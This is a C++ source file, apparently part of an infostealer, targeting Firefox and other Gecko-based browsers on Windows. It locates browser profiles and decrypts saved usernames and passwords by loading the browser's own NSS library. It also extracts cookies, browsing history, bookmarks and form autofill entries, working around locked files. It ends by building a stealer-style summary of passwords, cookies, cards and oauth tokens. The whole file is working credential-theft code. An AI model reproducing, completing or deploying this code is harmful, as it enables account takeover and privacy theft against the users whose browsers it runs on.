#include "gecko.h"
#include "minidb.h"
#include "minijson.h"
#include "fhandle.h"
#include "../utils/crypto.h"
#include "../utils/str.h"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <ctime>
#include <map>
#include <cctype>

namespace fs = std::filesystem;

static std::string Env(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

static std::string Lower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

static std::string Clean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
    }
    return s;
}

static std::string FmtTs(long long unix) {
    if (unix <= 0) return "-";
    time_t t = (time_t)unix;
    struct tm* g = gmtime(&t);
    if (!g) return "-";
    char b[32];
    snprintf(b, sizeof(b), "%04d-%02d-%02d %02d:%02d:%02d", g->tm_year + 1900,
             g->tm_mon + 1, g->tm_mday, g->tm_hour, g->tm_min, g->tm_sec);
    return b;
}

static bool HasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}

static std::wstring ExeDirOf(const std::wstring& exe) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return L"";
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    std::wstring out;
    if (Process32FirstW(s, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exe.c_str()) != 0) continue;
            HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                                    pe.th32ProcessID);
            if (!hp) continue;
            wchar_t path[MAX_PATH * 2];
            DWORD n = MAX_PATH * 2;
            if (QueryFullProcessImageNameW(hp, 0, path, &n)) {
                std::wstring p(path, n);
                size_t k = p.find_last_of(L"\\/");
                out = (k == std::wstring::npos) ? L"" : p.substr(0, k);
                CloseHandle(hp);
                break;
            }
            CloseHandle(hp);
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
    return out;
}

// ---- NSS (carga dinamica, sin link) ----
struct SECItem {
    int type;
    unsigned char* data;
    unsigned int len;
};

struct NssCtx {
    HMODULE h = nullptr;
    int (*Init)(const char*) = nullptr;
    int (*Decrypt)(SECItem*, SECItem*, void*) = nullptr;
    void (*Free)(SECItem*, int) = nullptr;
    int (*Shutdown)(void) = nullptr;
};

static bool LoadNss(const std::wstring& dll, NssCtx& c) {
    c = NssCtx();
    // nss3.dll arrastra mozglue/softokn/etc. de su propio dir: hay que ponerlo
    // en la ruta de busqueda o LoadLibrary falla con 126.
    size_t k = dll.find_last_of(L"\\/");
    if (k != std::wstring::npos) SetDllDirectoryW(dll.substr(0, k).c_str());
    HMODULE h = LoadLibraryW(dll.c_str());
    SetDllDirectoryW(nullptr);
    if (!h) h = LoadLibraryExW(dll.c_str(), nullptr, LOAD_WITH_ALTERED_SEARCH_PATH);
    if (!h) return false;
    c.Init = (int (*)(const char*))GetProcAddress(h, "NSS_Init");
    c.Decrypt = (int (*)(SECItem*, SECItem*, void*))GetProcAddress(h, "PK11SDR_Decrypt");
    c.Free = (void (*)(SECItem*, int))GetProcAddress(h, "SECITEM_ZfreeItem");
    c.Shutdown = (int (*)(void))GetProcAddress(h, "NSS_Shutdown");
    if (!c.Init || !c.Decrypt || !c.Free || !c.Shutdown) {
        FreeLibrary(h);
        c = NssCtx();
        return false;
    }
    c.h = h;
    return true;
}

static std::wstring NssDllFor(const std::string& exeA) {
    std::wstring exe = Utf8ToWide(exeA);
    std::wstring d = ExeDirOf(exe);
    if (!d.empty()) {
        std::wstring p = d + L"\\nss3.dll";
        if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
    }
    std::string appdata = Env(L"APPDATA");
    std::string local = Env(L"LOCALAPPDATA");
    const char* cands[] = {
        "C:\\Program Files\\Mozilla Firefox\\nss3.dll",
        "C:\\Program Files (x86)\\Mozilla Firefox\\nss3.dll",
        nullptr, nullptr, nullptr, nullptr,
    };
    std::string extra[4] = {
        local + "\\Mozilla Firefox\\nss3.dll",
        local + "\\Zen\\nss3.dll",
        local + "\\Floorp\\nss3.dll",
        local + "\\Waterfox\\nss3.dll",
    };
    for (int i = 0; i < 6; i++) {
        const char* c = (i < 2) ? cands[i] : extra[i - 2].c_str();
        std::wstring w = Utf8ToWide(c);
        if (GetFileAttributesW(w.c_str()) != INVALID_FILE_ATTRIBUTES) return w;
    }
    (void)appdata;
    return L"";
}

static bool CopyToTempProfile(const std::string& prof, std::wstring& tmpDir) {
    wchar_t tp[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tp)) return false;
    tmpDir = std::wstring(tp) + L"ng" + std::to_wstring(GetTickCount64());
    if (!CreateDirectoryW(tmpDir.c_str(), nullptr)) return false;
    const char* files[] = {"key4.db", "cert9.db", "pkcs11.txt"};
    for (auto f : files) {
        std::wstring src = Utf8ToWide(prof + "\\" + f);
        std::wstring dst = tmpDir + L"\\" + Utf8ToWide(f);
        CopyFileW(src.c_str(), dst.c_str(), FALSE);
    }
    return true;
}

static void RemoveTempProfile(const std::wstring& tmpDir) {
    const wchar_t* files[] = {L"key4.db", L"cert9.db", L"pkcs11.txt"};
    for (auto f : files) DeleteFileW((tmpDir + L"\\" + f).c_str());
    RemoveDirectoryW(tmpDir.c_str());
}

static bool NssDecrypt(NssCtx& nss, const std::vector<uint8_t>& enc, std::string& out) {
    out.clear();
    if (enc.empty()) return false;
    SECItem in;
    in.type = 0;
    in.data = (unsigned char*)enc.data();
    in.len = (unsigned int)enc.size();
    SECItem res;
    res.type = 0;
    res.data = nullptr;
    res.len = 0;
    if (nss.Decrypt(&in, &res, nullptr) != 0 || !res.data || !res.len) return false;
    out.assign((char*)res.data, res.len);
    nss.Free(&res, 0);
    return !out.empty();
}

// ---- SQLite (copia o lectura con handle duplicado) ----
static bool OpenGeckoDb(const std::string& db, const std::vector<DWORD>& pids, MiniDb& d) {
    if (d.open(db)) return true;
    if (pids.empty()) return false;
    std::vector<uint8_t> buf;
    if (!ReadLockedFile(pids, db, buf)) return false;
    return d.openMem(buf);
}

static std::string CellText(const Cell& c) {
    if (c.k == 3) return c.t;
    if (c.k == 1) return std::to_string(c.i);
    return {};
}

static long long CellInt(const Cell& c) {
    return c.k == 1 ? c.i : 0;
}

static void ExtractGeckoCookies(const std::string& prof, const std::vector<DWORD>& pids,
                                std::string& out, long& n) {
    std::string db = prof + "\\cookies.sqlite";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenGeckoDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("moz_cookies",
                  {"host", "name", "value", "path", "expiry", "isSecure", "isHttpOnly"}, rows))
        return;
    for (auto& r : rows) {
        std::string host = Clean(CellText(r[0]));
        std::string name = Clean(CellText(r[1]));
        std::string val = Clean(CellText(r[2]));
        if (host.empty() || name.empty()) continue;
        std::string path = CellText(r[3]);
        if (path.empty()) path = "/";
        long long exp = CellInt(r[4]);
        if (exp <= 0) exp = (long long)time(nullptr) + 31536000LL;
        bool sec = CellInt(r[5]) != 0;
        bool http = CellInt(r[6]) != 0;
        out += http ? "#HttpOnly_" : "";
        out += host;
        out += '\t';
        out += (!host.empty() && host[0] == '.') ? "TRUE" : "FALSE";
        out += '\t';
        out += path;
        out += '\t';
        out += sec ? "TRUE" : "FALSE";
        out += '\t';
        out += std::to_string(exp);
        out += '\t';
        out += name;
        out += '\t';
        out += val;
        out += '\n';
        n++;
    }
}

static void ExtractGeckoHistory(const std::string& prof, const std::vector<DWORD>& pids,
                                std::string& out, long& n) {
    std::string db = prof + "\\places.sqlite";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenGeckoDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("moz_places", {"url", "title", "visit_count", "last_visit_date"}, rows))
        return;
    struct HR {
        std::string url;
        std::string title;
        long long visits;
        long long ts;
    };
    std::vector<HR> v;
    for (auto& r : rows) {
        std::string u = Clean(CellText(r[0]));
        if (u.empty()) continue;
        long long ts = CellInt(r[3]) / 1000000LL;
        if (ts < 0) ts = 0;
        v.push_back({u, Clean(CellText(r[1])), CellInt(r[2]), ts});
    }
    std::sort(v.begin(), v.end(), [](const HR& a, const HR& b) { return a.ts > b.ts; });
    for (size_t i = 0; i < v.size() && i < 2000; i++) {
        out += "[" + FmtTs(v[i].ts) + "] [x" + std::to_string(v[i].visits) + "] " + v[i].url;
        if (!v[i].title.empty()) out += " :: " + v[i].title;
        out += "\n";
        n++;
    }
    // Bookmarks: moz_bookmarks(type=1) -> fk(moz_places.id)
    std::vector<std::vector<Cell>> bms;
    if (d.select("moz_bookmarks", {"fk", "title", "parent"}, bms)) {
        std::vector<std::vector<Cell>> pls;
        std::map<long long, std::string> idUrl;
        if (d.select("moz_places", {"id", "url"}, pls)) {
            for (auto& pr : pls) idUrl[CellInt(pr[0])] = CellText(pr[1]);
        }
        std::map<long long, std::pair<long long, std::string>> folders;
        for (auto& b : bms) {
            long long fk = CellInt(b[0]);
            std::string t = Clean(CellText(b[1]));
            auto it = idUrl.find(fk);
            if (it == idUrl.end() || it->second.empty()) continue;
            out += "[bookmarks] " + (t.empty() ? it->second : t) + " -> " + it->second + "\n";
            n++;
        }
        (void)folders;
    }
}

static void ExtractGeckoForm(const std::string& prof, const std::vector<DWORD>& pids,
                             std::string& out, long& n) {
    std::string db = prof + "\\formhistory.sqlite";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenGeckoDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("moz_formhistory", {"fieldname", "value", "timesUsed"}, rows)) return;
    for (auto& r : rows) {
        std::string f = Clean(CellText(r[0]));
        std::string v = Clean(CellText(r[1]));
        if (f.empty() || v.empty()) continue;
        out += f + " = " + v + " (x" + std::to_string(CellInt(r[2])) + ")\n";
        n++;
    }
}

static void ExtractGeckoPasswords(const std::string& prof, NssCtx& nss,
                                  const std::string& gname, std::string& out, long& n) {
    std::string f = prof + "\\logins.json";
    if (!HasFile(f)) return;
    std::ifstream in(f, std::ios::binary);
    if (!in) return;
    std::string body((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    J root;
    if (!JParse(body, root)) return;
    const J* arr = JGet(root, "logins");
    if (!arr || arr->t != 5) return;
    for (auto& e : arr->a) {
        const J* hu = JGet(e, "hostname");
        const J* eu = JGet(e, "encryptedUsername");
        const J* ep = JGet(e, "encryptedPassword");
        if (!hu || hu->t != 4 || !eu || eu->t != 4 || !ep || ep->t != 4) continue;
        std::vector<uint8_t> ub = B64Decode(eu->s);
        std::vector<uint8_t> pb = B64Decode(ep->s);
        std::string user, pw;
        if (!NssDecrypt(nss, ub, user)) continue;
        if (!NssDecrypt(nss, pb, pw)) continue;
        user = Clean(user);
        pw = Clean(pw);
        if (user.empty() && pw.empty()) continue;
        out += "[" + gname + "] " + Clean(hu->s) + " | " + user + " | " + pw + "\n";
        n++;
    }
}

// ---- Descubrimiento ----
struct GeckoApp {
    const char* name;
    const char* base;  // bajo %APPDATA% (con \\ como separador)
    const char* ini;
    const char* exe;
};

static const GeckoApp kGecko[] = {
    {"firefox", "Mozilla\\Firefox", "profiles.ini", "firefox.exe"},
    {"zen", "Zen", "profiles.ini", "zen.exe"},
    {"floorp", "Floorp", "profiles.ini", "floorp.exe"},
    {"waterfox", "Waterfox", "profiles.ini", "waterfox.exe"},
    {"librewolf", "librewolf", "profiles.ini", "librewolf.exe"},
};

static std::string Trim(std::string s) {
    while (!s.empty() && (s.back() == '\r' || s.back() == '\n' || s.back() == ' ' || s.back() == '\t'))
        s.pop_back();
    size_t i = 0;
    while (i < s.size() && (s[i] == ' ' || s[i] == '\t')) i++;
    return s.substr(i);
}

// Parsea profiles.ini: secciones [ProfileN] con Path= + IsRelative=
static void GeckoProfiles(const std::string& appBase, const std::string& ini,
                          std::vector<std::string>& out) {
    std::string f = appBase + "\\" + ini;
    std::ifstream in(Utf8ToWide(f).c_str(), std::ios::binary);
    if (!in) return;
    std::string body((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    std::string cur;
    std::string path;
    bool rel = true;
    auto flush = [&]() {
        if (cur.rfind("Profile", 0) == 0 && !path.empty()) {
            for (auto& c : path) {
                if (c == '/') c = '\\';
            }
            std::string full = rel ? (appBase + "\\" + path) : path;
            if (HasFile(full + "\\cookies.sqlite") || HasFile(full + "\\logins.json")
                || HasFile(full + "\\places.sqlite"))
                out.push_back(full);
        }
        cur.clear();
        path.clear();
        rel = true;
    };
    size_t i = 0;
    while (i < body.size()) {
        size_t j = body.find('\n', i);
        std::string ln = Trim((j == std::string::npos) ? body.substr(i) : body.substr(i, j - i));
        i = (j == std::string::npos) ? body.size() : j + 1;
        if (ln.size() >= 2 && ln.front() == '[' && ln.back() == ']') {
            flush();
            cur = ln.substr(1, ln.size() - 2);
        } else if (ln.rfind("Path=", 0) == 0) {
            path = ln.substr(5);
        } else if (ln.rfind("IsRelative=", 0) == 0) {
            rel = (ln.substr(11) != "0");
        }
    }
    flush();
}

static void ScanGeckoBase(const std::string& appBase, std::vector<std::string>& out) {
    std::error_code ec;
    fs::directory_iterator it(appBase + "\\Profiles", ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string p = e.path().string();
            if (HasFile(p + "\\cookies.sqlite") || HasFile(p + "\\logins.json"))
                out.push_back(p);
        }
    }
}

void StealGecko(BrowserOut& o) {
    std::string roam = Env(L"APPDATA");
    if (roam.empty()) return;
    struct Found {
        std::string name;
        std::string path;
        std::string exe;
    };
    std::vector<Found> found;
    for (auto& g : kGecko) {
        std::string base = roam + "\\" + g.base;
        std::vector<std::string> profs;
        GeckoProfiles(base, g.ini, profs);
        if (profs.empty()) ScanGeckoBase(base, profs);
        std::sort(profs.begin(), profs.end());
        profs.erase(std::unique(profs.begin(), profs.end()), profs.end());
        for (auto& p : profs) found.push_back({g.name, p, g.exe});
    }
    if (found.empty()) return;

    // Un NSS por exe (la dll se comparte entre perfiles del mismo navegador)
    std::map<std::string, NssCtx> nssByExe;
    std::map<std::string, std::wstring> dllByExe;
    for (auto& f : found) {
        if (nssByExe.count(f.exe)) continue;
        std::wstring dll = NssDllFor(f.exe);
        NssCtx c;
        if (!dll.empty() && LoadNss(dll, c)) {
            nssByExe[f.exe] = c;
            dllByExe[f.exe] = dll;
        }
    }

    for (auto& f : found) {
        BrowserData it;
        it.name = f.name;
        std::vector<DWORD> pids;
        TokenPids(f.exe.substr(0, f.exe.size() - 4), pids);
        long n0 = 0;
        ExtractGeckoCookies(f.path, pids, it.cookies, n0);
        it.nck += n0;
        n0 = 0;
        ExtractGeckoHistory(f.path, pids, it.history, n0);
        it.nhist += n0;
        n0 = 0;
        ExtractGeckoForm(f.path, pids, it.autofill, n0);
        it.nauto += n0;
        auto nit = nssByExe.find(f.exe);
        if (nit != nssByExe.end()) {
            // init directo; fallback a copias en TEMP si el perfil esta bloqueado
            bool inited = (nit->second.Init(f.path.c_str()) == 0);
            std::wstring tmp;
            if (!inited && CopyToTempProfile(f.path, tmp)) {
                std::string ta = WideToUtf8(tmp);
                inited = (nit->second.Init(ta.c_str()) == 0);
                if (!inited) {
                    RemoveTempProfile(tmp);
                    tmp.clear();
                }
            }
            if (inited) {
                n0 = 0;
                ExtractGeckoPasswords(f.path, nit->second, f.name, it.passwords, n0);
                it.npw += n0;
                nit->second.Shutdown();
                if (!tmp.empty()) RemoveTempProfile(tmp);
            }
        }
        o.npw += it.npw;
        o.nck += it.nck;
        o.nhist += it.nhist;
        o.nauto += it.nauto;
        o.items.push_back(std::move(it));
    }
    for (auto& kv : nssByExe) {
        if (kv.second.h) FreeLibrary(kv.second.h);
    }

    o.nbrowsers = (int)o.items.size();
    std::string r = "\xF0\x9F\x8C\x90" "Browsers" "\xF0\x9F\x8C\x90" "\n";
    for (auto& s : o.items) {
        r += "  \xE2\x80\xA2" " " + s.name + ": " + std::to_string(s.npw) + " passwords, "
           + std::to_string(s.nck) + " cookies, " + std::to_string(s.ncard) + " cards, "
           + std::to_string(s.ngoogle) + " oauth, " + std::to_string(s.ngoogle_acc)
           + " gacc, " + std::to_string(s.ngoogle_ck) + " gck\n";
    }
    r += "  \xE2\x80\xA2" " Totals: " + std::to_string(o.nbrowsers) + " browsers, "
       + std::to_string(o.npw) + " passwords, " + std::to_string(o.nck) + " cookies, "
       + std::to_string(o.ncard) + " cards, " + std::to_string(o.nhist) + " history, "
       + std::to_string(o.ngoogle) + " oauth, " + std::to_string(o.ngoogle_acc)
       + " gacc, " + std::to_string(o.ngoogle_ck) + " gck";
    o.summary = r;
}
